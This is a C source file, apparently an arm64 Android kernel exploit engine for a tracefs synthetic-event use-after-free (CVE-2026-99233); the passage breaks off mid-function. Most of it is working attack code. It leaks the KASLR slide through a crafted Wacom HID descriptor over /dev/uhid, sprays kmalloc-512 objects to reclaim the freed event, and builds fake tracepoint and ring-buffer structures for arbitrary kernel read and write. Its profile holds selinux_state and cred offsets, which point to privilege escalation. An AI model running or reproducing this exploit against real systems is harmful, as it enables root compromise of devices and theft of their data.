/*
 * W61821T - CVE-2026-99233 (tracefs synthetic-event UAF) engine, own frame.
 *
 * PYB110 6.18.21 (g7fcbff) first.  This is our own implementation, not a
 * port of the reference harness: profile-driven, per-write read-back
 * verification through the same UAF read channel, retry on miss.
 *
 * Routes:
 *   leak   - wacom serial OOB read (these anchors)      -> slide + uhid base
 *   read   - synth UAF: fake event field is a dynamic string; hist onmatch
 *            passes the target pointer, the kernel copies memory at it into
 *            the real trace buffer                                (verified)
 *   write  - same UAF with a fake ring buffer whose data page is
 *            target-0x24; verify by reading target-8/target back, retry
 *
 * Everything is one static arm64 binary; no libc assumptions beyond bionic.
 */

#define _GNU_SOURCE 1
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"

/* ------------------------------------------------------------------ */
/* crash-survivable logging                                            */
/* ------------------------------------------------------------------ */

static int g_logfd = -1;
static uint8_t g_req[4096];    /* prebuilt spray request, reused verbatim */
static uint8_t g_desc[512];

static void log_open(void)
{
    const char *path = getenv("SHARK_LOG");

    if (!path || !*path)
        return;
    g_logfd = open(path, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
}

/* Every line is fsync'd: a kernel panic must not lose the last milestone. */
static void LOG(const char *fmt, ...)
{
    char buf[512];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf) - 2, fmt, ap);
    va_end(ap);
    if (n < 0)
        return;
    if (n < (int)sizeof(buf) - 2) {
        buf[n++] = '\n';
    }
    if (g_logfd >= 0) {
        if (write(g_logfd, buf, n) != n)
            ;
        fsync(g_logfd);
    }
    if (write(2, buf, n) != n)
        ;
}

/* ------------------------------------------------------------------ */
/* profile                                                            */
/* ------------------------------------------------------------------ */

struct prof {
    char release[128];
    uint64_t worker_link;        /* uhid_device_add_worker */
    uint64_t selinux_state;      /* selinux_state           */
    uint64_t raw_event_synth;    /* trace_event_raw_event_synth */
    uint64_t clock_zero;         /* pcibios_default_alignment   */
    uint64_t global_trace;
    uint64_t init_task;
    uint64_t kaslr_idx;          /* report index of worker.func */
    uint64_t waitq_self;         /* uhid+0x1170 on 6.18 */
    uint64_t read_base;          /* uhid+0x50   on 6.18 */
    uint64_t input_buf_off;      /* uhid+0x4e   on 6.18 */
    uint64_t ts_tasks, ts_pid, ts_real_cred, ts_cred, ts_comm;
};

static struct prof g_p;

static int prof_load(const char *path)
{
    FILE *f = fopen(path, "r");
    char line[256];

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        char *eq = strchr(line, '=');
        char *v;
        if (!eq || line[0] == '#')
            continue;
        *eq = 0;
        v = eq + 1;
        v[strcspn(v, "\r\n")] = 0;
        if (!strcmp(line, "release")) snprintf(g_p.release, sizeof(g_p.release), "%s", v);
        else if (!strcmp(line, "worker_link")) g_p.worker_link = strtoull(v, 0, 0);
        else if (!strcmp(line, "selinux_link")) g_p.selinux_state = strtoull(v, 0, 0);
        else if (!strcmp(line, "raw_event_synth")) g_p.raw_event_synth = strtoull(v, 0, 0);
        else if (!strcmp(line, "clock_zero")) g_p.clock_zero = strtoull(v, 0, 0);
        else if (!strcmp(line, "global_trace")) g_p.global_trace = strtoull(v, 0, 0);
        else if (!strcmp(line, "init_task")) g_p.init_task = strtoull(v, 0, 0);
        else if (!strcmp(line, "kaslr_idx")) g_p.kaslr_idx = strtoull(v, 0, 0);
        else if (!strcmp(line, "uhid_waitq_self")) g_p.waitq_self = strtoull(v, 0, 0);
        else if (!strcmp(line, "uhid_serial_read_base_off")) g_p.read_base = strtoull(v, 0, 0);
        else if (!strcmp(line, "uhid_input_buf_data_off")) g_p.input_buf_off = strtoull(v, 0, 0);
        else if (!strcmp(line, "ts_off_tasks")) g_p.ts_tasks = strtoull(v, 0, 0);
        else if (!strcmp(line, "ts_off_pid")) g_p.ts_pid = strtoull(v, 0, 0);
        else if (!strcmp(line, "ts_off_real_cred")) g_p.ts_real_cred = strtoull(v, 0, 0);
        else if (!strcmp(line, "ts_off_cred")) g_p.ts_cred = strtoull(v, 0, 0);
        else if (!strcmp(line, "ts_off_comm")) g_p.ts_comm = strtoull(v, 0, 0);
    }
    fclose(f);
    return g_p.worker_link && g_p.raw_event_synth ? 0 : -1;
}

/* ------------------------------------------------------------------ */
/* uhid                                                               */
/* ------------------------------------------------------------------ */

static int uhid_open_dev(void)
{
    return open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
}

static int uhid_send(int fd, uint32_t type, const void *req, size_t len)
{
    char buf[4380];
    uint32_t t = type;

    if (len > sizeof(buf) - 4)
        return -1;
    memset(buf, 0, sizeof(buf));
    memcpy(buf, &t, 4);
    if (req)
        memcpy(buf + 4, req, len);
    return write(fd, buf, len + 4) == (ssize_t)(len + 4) ? 0 : -1;
}

/* Wacom multi-report anchor: report id r+1 reads the 32-bit word at
 * uhid + read_base + 4*indices[r].  Same construction we use in the
 * 99491 chain, only re-encoded here. */
static size_t hid_item(uint8_t *o, size_t n, uint8_t base, const uint8_t *d, int dl)
{
    o[n++] = base | (dl == 0 ? 0 : dl == 1 ? 1 : dl == 2 ? 2 : 3);
    memcpy(o + n, d, dl);
    return n + dl;
}

static size_t build_anchor_desc(uint8_t *d, const uint16_t *idx, int n)
{
    size_t o = 0;
    uint8_t b1;

    o = hid_item(d, o, 0x04, (uint8_t[]){ 0x0d }, 1);       /* usage page digitizer */
    o = hid_item(d, o, 0x08, (uint8_t[]){ 0x02 }, 1);
    o = hid_item(d, o, 0xa0, (uint8_t[]){ 0x01 }, 1);       /* collection */
    o = hid_item(d, o, 0x04, (uint8_t[]){ 0x0d }, 1);
    o = hid_item(d, o, 0x08, (uint8_t[]){ 0x20 }, 1);
    o = hid_item(d, o, 0xa0, (uint8_t[]){ 0x00 }, 1);
    for (int k = 0; k < n; k++) {
        uint8_t rid = (uint8_t)(k + 1);
        uint16_t umax = (uint16_t)(0x100 + idx[k] - 1);
        uint8_t u16[2] = { (uint8_t)umax, (uint8_t)(umax >> 8) };

        o = hid_item(d, o, 0x84, &rid, 1);                  /* report id */
        o = hid_item(d, o, 0x04, (uint8_t[]){ 0x0d }, 1);
        o = hid_item(d, o, 0x08, (uint8_t[]){ 0x32 }, 1);   /* in range */
        o = hid_item(d, o, 0x14, (uint8_t[]){ 0 }, 1);      /* logical min */
        o = hid_item(d, o, 0x24, (uint8_t[]){ 1 }, 1);      /* logical max */
        o = hid_item(d, o, 0x74, (uint8_t[]){ 8 }, 1);      /* size */
        o = hid_item(d, o, 0x94, (uint8_t[]){ 1 }, 1);      /* count */
        o = hid_item(d, o, 0x80, (uint8_t[]){ 0x02 }, 1);   /* input */
        o = hid_item(d, o, 0x04, (uint8_t[]){ 0x0d }, 1);
        o = hid_item(d, o, 0x18, (uint8_t[]){ 0x00, 0x01 }, 2);  /* usage min */
        o = hid_item(d, o, 0x28, u16, 2);                        /* usage max */
        o = hid_item(d, o, 0x08, (uint8_t[]){ 0x5b }, 1);        /* serial */
        o = hid_item(d, o, 0x14, (uint8_t[]){ 0 }, 1);
        o = hid_item(d, o, 0x24, (uint8_t[]){ 0xff, 0xff, 0xff, 0x7f }, 4);
        o = hid_item(d, o, 0x74, (uint8_t[]){ 32 }, 1);
        o = hid_item(d, o, 0x94, (uint8_t[]){ 1 }, 1);
        b1 = 0x02;
        o = hid_item(d, o, 0x80, &b1, 1);
    }
    o = hid_item(d, o, 0xc0, 0, 0);
    o = hid_item(d, o, 0xc0, 0, 0);
    return o;
}

struct anchor {
    int fd;
    int evfd;
    int evfds[6];
    int nev;
    char node[128];
    uint16_t idx[16];
    int nidx;
};

struct node_snap { char n[64][16]; int cnt; };

static void snap_events(struct node_snap *s)
{
    DIR *d = opendir("/dev/input");
    struct dirent *e;

    s->cnt = 0;
    if (!d)
        return;
    while ((e = readdir(d)) && s->cnt < 64) {
        if (!strncmp(e->d_name, "event", 5))
            snprintf(s->n[s->cnt++], 16, "%s", e->d_name);
    }
    closedir(d);
}

static int snap_has(const struct node_snap *s, const char *name)
{
    for (int i = 0; i < s->cnt; i++)
        if (!strcmp(s->n[i], name))
            return 1;
    return 0;
}

static int evdev_find_new(const struct node_snap *before, long timeout_ms,
                          char *node, size_t cap)
{
    long waited = 0;

    while (waited < timeout_ms) {
        DIR *d = opendir("/dev/input");
        struct dirent *e;
        if (d) {
            while ((e = readdir(d))) {
                char path[160], nm[64];
                int fd;
                if (strncmp(e->d_name, "event", 5) || snap_has(before, e->d_name))
                    continue;
                snprintf(path, sizeof(path), "/dev/input/%s", e->d_name);
                fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
                if (fd < 0)
                    continue;
                if (ioctl(fd, EVIOCGNAME(sizeof(nm)), nm) >= 0 && !strncmp(nm, "wacom", 5)) {
                    close(fd);
                    snprintf(node, cap, "%s", path);
                    closedir(d);
                    return 0;
                }
                close(fd);
            }
            closedir(d);
        }
        usleep(20000);
        waited += 20;
    }
    return -1;
}

static int evdev_open_new(const char *name_sub, long timeout_ms, char *node, size_t cap)
{
    (void)name_sub;
    long waited = 0;
    while (waited < timeout_ms) {
        DIR *d = opendir("/dev/input");
        struct dirent *e;
        if (d) {
            while ((e = readdir(d))) {
                char path[160], nm[64];
                int fd;
                if (strncmp(e->d_name, "event", 5))
                    continue;
                snprintf(path, sizeof(path), "/dev/input/%s", e->d_name);
                fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
                if (fd < 0)
                    continue;
                if (ioctl(fd, EVIOCGNAME(sizeof(nm)), nm) >= 0 &&
                    !strncmp(nm, "wacom", 5)) {
                    close(fd);
                    snprintf(node, cap, "%s", path);
                    closedir(d);
                    return 0;
                }
                close(fd);
            }
            closedir(d);
        }
        usleep(20000);
        waited += 20;
    }
    return -1;
}

/* uhid needs its START handshake; GET/SET_REPORT requests must be answered
 * before the driver delivers input reports. */
static int uhid_pump_start(int fd, long timeout_ms)
{
    char buf[4380];
    long waited = 0;

    while (waited < timeout_ms) {
        ssize_t r = read(fd, buf, sizeof(buf));
        if (r >= 4) {
            uint32_t t;
            memcpy(&t, buf, 4);
            if (t == UHID_START)
                return 0;
            if (t == UHID_GET_REPORT || t == UHID_SET_REPORT) {
                uint32_t id;
                uint16_t z = 0;
                char rep[12];
                memcpy(&id, buf + 4, 4);
                memset(rep, 0, sizeof(rep));
                memcpy(rep, &(uint32_t){ t + 1 }, 4);
                memcpy(rep + 4, &id, 4);
                memcpy(rep + 8, &z, 2);
                memcpy(rep + 10, &z, 2);
                write(fd, rep, 12);
            }
            continue;
        }
        usleep(5000);
        waited += 5;
    }
    return -1;
}

static int anchor_open(struct anchor *a, const uint16_t *idx, int n)
{
    uint8_t desc[1024], req[4096];
    struct node_snap before;
    size_t dl;
    char node[128];

    memset(a, 0, sizeof(*a));
    a->fd = uhid_open_dev();
    if (a->fd < 0)
        return -1;
    dl = build_anchor_desc(desc, idx, n);
    snap_events(&before);
    memset(req, 0, sizeof(req));
    snprintf((char *)req, 128, "wacom-anchor");
    /* struct uhid_create2_req: name 0, phys 128, uniq 192, rd_size 256,
     * bus 258, vendor 260, product 264, version 268, country 272,
     * rd_data 276. */
    memcpy(req + 256, &(uint16_t){ (uint16_t)dl }, 2);
    memcpy(req + 258, &(uint16_t){ 0x03 }, 2);
    memcpy(req + 260, &(uint32_t){ 0x056a }, 4);
    memcpy(req + 264, &(uint32_t){ 0x2200 }, 4);
    memcpy(req + 276, desc, dl);
    if (uhid_send(a->fd, UHID_CREATE2, req, 276 + dl))
        return -1;
    if (uhid_pump_start(a->fd, 3000))
        return -1;
    if (evdev_find_new(&before, 3000, node, sizeof(node)))
        return -1;
    snprintf(a->node, sizeof(a->node), "%s", node);
    a->evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (a->evfd < 0)
        return -1;
    /* The anchor may expose more than one input node (pen/touch/pad).  Open
     * every new wacom node so the serial event is caught wherever it lands. */
    a->evfds[a->nev++] = a->evfd;
    for (int i = 0; i < before.cnt + 8 && a->nev < 6; i++) {
        char p2[160];
        int fd2;
        snprintf(p2, sizeof(p2), "/dev/input/event%d", i);
        if (snap_has(&before, strrchr(p2, '/') + 1))
            continue;
        fd2 = open(p2, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd2 < 0)
            continue;
        a->evfds[a->nev++] = fd2;
    }
    memcpy(a->idx, idx, sizeof(uint16_t) * n);
    a->nidx = n;
    return 0;
}

static int read_serial_any(const int *fds, int n, uint32_t *v, long timeout_ms)
{
    struct input_event ev;
    long waited = 0;

    while (waited < timeout_ms) {
        int got = 0;
        for (int i = 0; i < n; i++) {
            while (read(fds[i], &ev, sizeof(ev)) == sizeof(ev)) {
                got = 1;
                if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                    *v = (uint32_t)ev.value;
                    return 0;
                }
            }
        }
        usleep(2000);
        waited += 2;
        (void)got;
    }
    return -1;
}

/* UHID_INPUT2 request: u16 size, then the report bytes. */
static int uhid_input2(int fd, const uint8_t *data, uint16_t n)
{
    uint8_t req[2 + 4096];

    memcpy(req, &n, 2);
    memcpy(req + 2, data, n);
    return uhid_send(fd, UHID_INPUT2, req, 2 + n);
}

static int anchor_word(struct anchor *a, uint8_t rid, uint32_t *v)
{
    uint8_t rep[5] = { rid, 0x01, 0, 0, 0 };

    if (uhid_input2(a->fd, rep, sizeof(rep)))
        return -1;
    return read_serial_any(a->evfds, a->nev, v, 300);
}

static void anchor_reset(struct anchor *a)
{
    uint8_t rep[5] = { 1, 0x00, 0, 0, 0 };
    struct input_event ev;

    uhid_input2(a->fd, rep, sizeof(rep));
    for (int i = 0; i < a->nev; i++)
        while (read(a->evfds[i], &ev, sizeof(ev)) == sizeof(ev))
            ;
}


/* ------------------------------------------------------------------ */
/* tracefs                                                            */
/* ------------------------------------------------------------------ */

static int wr_file(const char *path, const char *data, size_t n)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    ssize_t w;

    if (fd < 0)
        return -1;
    w = write(fd, data, n);
    close(fd);
    return w == (ssize_t)n ? 0 : -1;
}

static int wr_str(const char *path, const char *s)
{
    return wr_file(path, s, strlen(s));
}

/* historical helper kept for --deltest; deletes on 6.18 must use a plain
 * write-only fd (wr_str), an O_APPEND fd is rejected. */
static int wr_append(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY | O_APPEND | O_CLOEXEC);
    ssize_t w;

    if (fd < 0)
        return -1;
    w = write(fd, s, strlen(s));
    close(fd);
    return w == (ssize_t)strlen(s) ? 0 : -1;
}

/* UAF spray: a 512-byte HID descriptor whose synth_event.tp (0x108 on 6.18)
 * is replaced by our fake tracepoint.  ref (0x18) = 2 so cleanup does not
 * free the uhid buffer. */
static int spray_reclaim(const uint64_t *tp, int count)
{
    uint8_t desc[512];
    uint8_t req[2 + 512];
    uint16_t n = sizeof(desc);
    int made = 0;

    memset(desc, 0, sizeof(desc));
    desc[0] = 0xfe;
    desc[1] = 0xff;
    desc[2] = 0x00;
    memcpy(desc + 0x18, &(uint32_t){ 2 }, 4);
    memcpy(desc + 0x108, tp, 8);
    memcpy(req, &n, 2);
    memcpy(req + 2, desc, sizeof(desc));
    for (int i = 0; i < count; i++) {
        int fd = uhid_open_dev();
        if (fd < 0)
            break;
        /* build the create2 request explicitly (name/phys/uniq empty) */
        {
            uint8_t c[4096];
            memset(c, 0, sizeof(c));
            memcpy(c, "ccx", 3);
            memcpy(c + 192, "ccx", 3);
            memcpy(c + 256, &(uint16_t){ (uint16_t)sizeof(desc) }, 2);
            memcpy(c + 258, &(uint16_t){ 0x03 }, 2);
            memcpy(c + 260, &(uint32_t){ 0xffff }, 4);
            memcpy(c + 264, &(uint32_t){ 0x9923 }, 4);
            memcpy(c + 276, desc, sizeof(desc));
            if (!uhid_send(fd, UHID_CREATE2, c, 276 + sizeof(desc)))
                made++;
        }
        /* keep fds open: they hold the kmemdup chunk */
    }
    return made;
}

/* Open the trigger file with O_TRUNC: event_trigger_regex_open() runs
 * unreg_all() at open, then we write the new command. */
static int trunc_wr(const char *path, const char *data)
{
    int fd = open(path, O_WRONLY | O_TRUNC | O_CLOEXEC);
    ssize_t w;

    if (fd < 0)
        return -1;
    if (data) {
        w = write(fd, data, strlen(data));
        close(fd);
        return w == (ssize_t)strlen(data) ? 0 : -1;
    }
    close(fd);
    return 0;
}

/* Keep the sprayed fds alive: each holds one 512-byte kmemdup chunk. */
static int g_spray_fds[256];
static int g_spray_n;

static int spray_prepare(int count)
{
    for (; g_spray_n < count && g_spray_n < 256; g_spray_n++) {
        int fd = uhid_open_dev();
        if (fd < 0)
            break;
        g_spray_fds[g_spray_n] = fd;
    }
    return g_spray_n;
}

/* Fresh devices each round: never destroy, so every allocation stays held
 * and covers the deferred-free window. */
static int spray_round(const uint64_t *tp, int count)
{
    uint8_t desc[512];
    uint8_t req[4096];
    uint16_t n = sizeof(desc);
    int made = 0;

    memset(desc, 0, sizeof(desc));
    desc[0] = 0xfe;
    desc[1] = 0xff;
    desc[2] = 0x00;
    memcpy(desc + 0x18, &(uint32_t){ 2 }, 4);
    memcpy(desc + 0x108, tp, 8);
    memset(req, 0, sizeof(g_req));
    memcpy(req, "ccx", 3);
    memcpy(req + 192, "ccx", 3);
    memcpy(req + 256, &n, 2);
    memcpy(req + 258, &(uint16_t){ 0x03 }, 2);
    memcpy(req + 260, &(uint32_t){ 0xffff }, 4);
    memcpy(req + 264, &(uint32_t){ 0x9923 }, 4);
    memcpy(req + 276, desc, sizeof(desc));
    for (int i = 0; i < count; i++) {
        int fd = uhid_open_dev();
        if (fd < 0)
            break;
        if (!uhid_send(fd, UHID_CREATE2, req, 276 + sizeof(desc)))
            made++;
    }
    return made;
}

#include <sys/wait.h>
#include <sys/xattr.h>

/* The freed chunk may land on another CPU's slab; pin one child per CPU so
 * every per-cpu freelist gets a chance to hand it to us. */
static void spray_all_cpus(uint64_t tp, int per_cpu)
{
    for (int cpu = 0; cpu < 8; cpu++) {
        pid_t pid = fork();
        if (pid == 0) {
            cpu_set_t cs;
            CPU_ZERO(&cs);
            CPU_SET(cpu, &cs);
            sched_setaffinity(0, sizeof(cs), &cs);
            spray_round(&tp, per_cpu);
            _exit(0);
        }
    }
    for (int i = 0; i < 8; i++)
        wait(NULL);
}

/* 512-byte carrier that persists in the kernel: an xattr value owns a
 * kmalloc-512 buffer starting at offset 0 and is only freed when the
 * attribute is removed or the file is deleted.  Unlike UHID_CREATE2 there
 * is no parse step that can free it behind our back. */
static int spray_fire(const uint64_t *tp, int count)
{
    uint8_t *desc = g_desc;
    uint8_t *req = g_req;
    int used = 0;

    (void)req;
    memset(desc, 0, sizeof(g_desc));
    memcpy(desc + 0x18, &(uint32_t){ 2 }, 4);
    memcpy(desc + 0x108, tp, 8);
    {
        int fd = open("/data/local/tmp/w6x", O_CREAT | O_WRONLY, 0644);
        if (fd >= 0)
            close(fd);
    }
    for (int i = 0; i < count; i++) {
        char name[32];
        snprintf(name, sizeof(name), "user.w%d", i);
        if (!setxattr("/data/local/tmp/w6x", name, desc, sizeof(g_desc), 0))
            used++;
    }
    return used;
}

static int spray_unused(const uint64_t *tp, int count);

/* One read of `target` through the synth-event UAF. */
static void dbg_dump(const char *label, const char *path)
{
    char b[512];
    int fd;
    ssize_t r;

    if (!getenv("SHARK_DEBUG"))
        return;
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { printf("[d] %s: open failed\n", label); return; }
    r = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (r < 0) r = 0;
    b[r] = 0;
    printf("[d] %s = [%s]\n", label, b);
}

static int synth_event_id(const char *ev)
{
    char path[160], buf[16];
    snprintf(path, sizeof(path), TR "/events/synthetic/%s/id", ev);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    int n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    return atoi(buf);
}

static int uaf_read(int afd, const uint8_t *graph, size_t glen, uint64_t target,
                    uint64_t fake_tp, uint8_t *out, size_t outcap)
{
    static uint8_t raw[1 << 20];
    char cmd[512];
    char ev[32];
    uint8_t input[2 + 4096];
    uint16_t n = (uint16_t)glen;
    void *pg;

    /* Unique per run: leftover synthetic events from a crashed run cannot
     * be deleted (their ref may have been sprayed over), so never reuse a
     * name that a dead run may still pin. */
    snprintf(ev, sizeof(ev), "sres%d", getpid());
    wr_file(TR "/trace", "", 0);
    wr_str(TR "/tracing_on", "1\n");
    usleep(50000);
    trunc_wr(TR "/events/power/suspend_resume/trigger",
             "hist:name=zpre:keys=common_pid:size=128\n");
    snprintf(cmd, sizeof(cmd), "%s u64 x\n", ev);
    wr_str(TR "/synthetic_events", cmd);
    dbg_dump("synth", TR "/synthetic_events");
    usleep(2000);

    memcpy(input, &n, 2);
    memcpy(input + 2, graph, glen);
    {
        int rc = uhid_send(afd, UHID_INPUT2, input, 2 + glen);
        if (getenv("SHARK_DEBUG"))
            printf("[d] graph send rc=%d glen=%zu errno=%d\n", rc, glen, errno);
        if (rc)
            return -1;
    }

    pg = mmap(0, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    wr_str(TR "/tracing_on", "1\n");
    trunc_wr(TR "/trace", "");
    wr_str(TR "/tracing_on", "1\n");
    snprintf(cmd, sizeof(cmd),
             "hist:name=zact:keys=common_pid:size=128:"
             "onmatch(kmem.rss_stat).trace(%s, 0x%llx) if common_pid == %d\n",
             ev, (unsigned long long)target, getpid());
    trunc_wr(TR "/events/kmem/rss_stat/trigger", cmd);
    dbg_dump("zact", TR "/events/kmem/rss_stat/trigger");
    trunc_wr(TR "/events/power/suspend_resume/trigger", "");
    usleep(2000);

    {
        int nodel = getenv("CC99233_NODEL") != NULL;
        int del = -1;
        spray_prepare(256);
        if (!nodel) {
            snprintf(cmd, sizeof(cmd), "!%s\n", ev);
            errno = 0;
            del = wr_str(TR "/synthetic_events", cmd);
            int del_err = errno;
            if (getenv("SHARK_DEBUG"))
                printf("[d] del rc=%d errno=%d\n", del, del_err);
            spray_fire(&fake_tp, 256);
        }
        if (getenv("SHARK_DEBUG"))
            printf("[d] spray del_rc=%d nodel=%d errno=%d\n", del, nodel, errno);
        dbg_dump("zact_after_delete", TR "/events/kmem/rss_stat/trigger");
    }
    if (pg != MAP_FAILED) {
        *(volatile uint8_t *)pg = 1;
        munmap(pg, 4096);
    }
    usleep(100000);
    trunc_wr(TR "/events/kmem/rss_stat/trigger", "");
    wr_str(TR "/tracing_on", "0\n");

    {
        long tot = 0;
        int eid = synth_event_id(ev);
        uint16_t want_type = eid > 0 ? (uint16_t)eid : 0x7ffe;
        if (getenv("SHARK_DEBUG"))
            printf("[d] scan type=0x%x (eid=%d)\n", want_type, eid);
    for (int cpu = 0; cpu < 8; cpu++) {
        char path[96];
        int fd;
        ssize_t r;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        while ((r = read(fd, raw, sizeof(raw))) > 0) {
            tot += r;
            for (ssize_t i = 0; i + 16 < r; i++) {
                uint16_t t;
                uint32_t pid, loc;
                memcpy(&t, raw + i, 2);
                if (t != want_type)
                    continue;
                memcpy(&pid, raw + i + 4, 4);
                if (pid != (uint32_t)getpid())
                    continue;
                memcpy(&loc, raw + i + 8, 4);
                {
                    unsigned off = loc & 0xffff, len = loc >> 16;
                    if (off < 12 || off > 256 || !len || len > 4096 || i + off + len > (size_t)r)
                        continue;
                    if (len > outcap)
                        len = outcap;
                    memcpy(out, raw + i + off, len);
                    close(fd);
                    return (int)len;
                }
            }
        }
        close(fd);
    }
    if (getenv("SHARK_DEBUG"))
        printf("[d] scanned %ld bytes, no matching record\n", tot);
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* fake graph (read route, 6.18 layout)                               */
/* ------------------------------------------------------------------ */

static void gput64(uint8_t *g, uint64_t base, uint64_t off, uint64_t v)
{
    memcpy(g + (off - base), &v, 8);
}

static void gput32(uint8_t *g, uint64_t base, uint64_t off, uint32_t v)
{
    memcpy(g + (off - base), &v, 4);
}

static void gput8(uint8_t *g, uint64_t base, uint64_t off, uint8_t v)
{
    g[off - base] = v;
}

/* Build the read graph for uhid base u.  Returns the blob length. */
static size_t build_read_graph(uint8_t *g, uint64_t u, uint64_t slide)
{
    uint64_t base = g_p.input_buf_off;   /* graph offsets are uhid-relative */
    uint64_t fake_tp = u + 0x800, funcs = u + 0x900, fake_file = u + 0xA00;
    uint64_t fake_call = u + 0xA80, fake_event = u + 0xB00;
    uint64_t fields = u + 0xC00, dyn = u + 0xC10, field = u + 0xC80;
    size_t len = (size_t)(0xCA8 - base);

    memset(g, 0, len);
    gput32(g, base, 0x808, 1);
    gput64(g, base, 0x838, funcs);
    gput64(g, base, 0x900, g_p.raw_event_synth + slide);
    gput64(g, base, 0x908, fake_file);
    gput64(g, base, 0xA10, fake_call);
    gput64(g, base, 0xA28, g_p.global_trace + slide);
    gput32(g, base, 0xAB0, 0x7ffe);
    gput64(g, base, 0xAD0, fake_event);
    gput64(g, base, 0xB28, fields);
    gput32(g, base, 0xB30, 1);
    gput64(g, base, 0xB38, dyn);
    gput32(g, base, 0xB40, 1);
    gput32(g, base, 0xB44, 1);
    gput64(g, base, 0xC00, field);
    gput64(g, base, 0xC10, field);
    gput64(g, base, 0xC90, 8);
    gput8(g, base, 0xCA1, 1);
    gput8(g, base, 0xCA2, 1);
    (void)fake_tp;
    return len;
}


/* ------------------------------------------------------------------ */
/* fake graph (write route, 6.18 layout)                              */
/* ------------------------------------------------------------------ */

/* Fake trace_array -> trace_buffer -> per_cpu -> buffer_page whose data
 * page is target-0x24; the synth write stores field0/field1 there. */
static size_t build_write_graph(uint8_t *g, uint64_t u, uint64_t slide,
                                uint64_t target, uint64_t v0, uint64_t v1)
{
    uint64_t base = g_p.input_buf_off;
    uint64_t fake_tp = u + 0x300, funcs = u + 0x380, fake_file = u + 0x100;
    uint64_t fake_call = u + 0x180, fake_event = u + 0x200, fields = u + 0x280;
    uint64_t field0 = u + 0x2A0, field1 = u + 0x2C0, fake_tr = u + 0x400;
    uint64_t fake_buf = u + 0x580, buffers = u + 0x680, fake_cpu = u + 0x6C0;
    uint64_t fake_page = u + 0x900;
    uint64_t data_page = target - 0x24;
    size_t len = (size_t)(0x1008 - base);

    memset(g, 0, len);
    gput64(g, base, 0x110, fake_call);
    gput64(g, base, 0x128, fake_tr);
    gput32(g, base, 0x1B0, 0);
    gput64(g, base, 0x1D0, fake_event);
    gput64(g, base, 0x228, fields);
    gput32(g, base, 0x230, 2);
    gput32(g, base, 0x244, 2);
    gput64(g, base, 0x280, field0);
    gput64(g, base, 0x288, field1);
    gput64(g, base, 0x2B0, 8);
    gput8(g, base, 0x2C1, 0);
    gput64(g, base, 0x2D0, 1);
    gput32(g, base, 0x2DC, 1);
    gput32(g, base, 0x308, 1);
    gput64(g, base, 0x338, funcs);
    gput64(g, base, 0x380, g_p.raw_event_synth + slide);
    gput64(g, base, 0x388, fake_file);
    gput64(g, base, 0x420, fake_buf);
    gput32(g, base, 0x584, 8);
    gput64(g, base, 0x590, 1u << 4);
    gput64(g, base, 0x5C8, buffers);
    gput64(g, base, 0x5E8, g_p.clock_zero + slide);
    gput32(g, base, 0x668, 0x1000);     /* subbuf_size  (6.18) */
    gput32(g, base, 0x670, 0x1000);     /* max_data_size (6.18) */
    gput64(g, base, 0x6A0, fake_cpu);
    gput32(g, base, 0x6C0, 4);
    gput64(g, base, 0x6D0, fake_buf);
    gput64(g, base, 0x6E8, 1);
    gput64(g, base, 0x708, fake_page);
    gput64(g, base, 0x710, fake_page);
    gput64(g, base, 0x718, fake_page);
    gput64(g, base, 0x720, fake_page);
    gput64(g, base, 0x768, 2);   /* committing=2 -> rb_start_commit makes it 3; rb_end_commit skips rb_set_commit_to_write */
    gput64(g, base, 0x900, fake_page);
    gput64(g, base, 0x908, fake_page);
    gput64(g, base, 0x938, data_page);
    (void)v0; (void)v1;
    return len;
}

/* One 99233 write attempt: the values travel in the hist action. */
static int uaf_write(int afd, const uint8_t *graph, size_t glen, uint64_t target,
                     uint64_t fake_tp, uint64_t v0, uint64_t v1)
{
    char cmd[512];
    char ev[32];
    uint8_t input[2 + 4096];
    uint16_t n = (uint16_t)glen;
    void *pg;

    snprintf(ev, sizeof(ev), "swr%d", getpid());
    wr_file(TR "/trace", "", 0);
    wr_str(TR "/tracing_on", "1\n");
    usleep(30000);
    trunc_wr(TR "/events/power/suspend_resume/trigger",
             "hist:name=zpre:keys=common_pid:size=128\n");
    snprintf(cmd, sizeof(cmd), "%s u64 f0; u64 f1\n", ev);
    wr_str(TR "/synthetic_events", cmd);
    LOG("[d] synth created");
    usleep(2000);

    memcpy(input, &n, 2);
    memcpy(input + 2, graph, glen);
    if (uhid_send(afd, UHID_INPUT2, input, 2 + glen))
        return -1;
    LOG("[d] graph sent");
    pg = mmap(0, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    /* Everything that can fault must happen BEFORE the hist is armed:
     * the rss_stat action fires on every fault of this task, and every
     * extra fire advances the fake ring buffer index. */
    spray_prepare(256);
    snprintf(cmd, sizeof(cmd),
             "hist:name=zact:keys=common_pid:size=128:"
             "onmatch(kmem.rss_stat).trace(%s, 0x%llx, 0x%llx) if common_pid == %d\n",
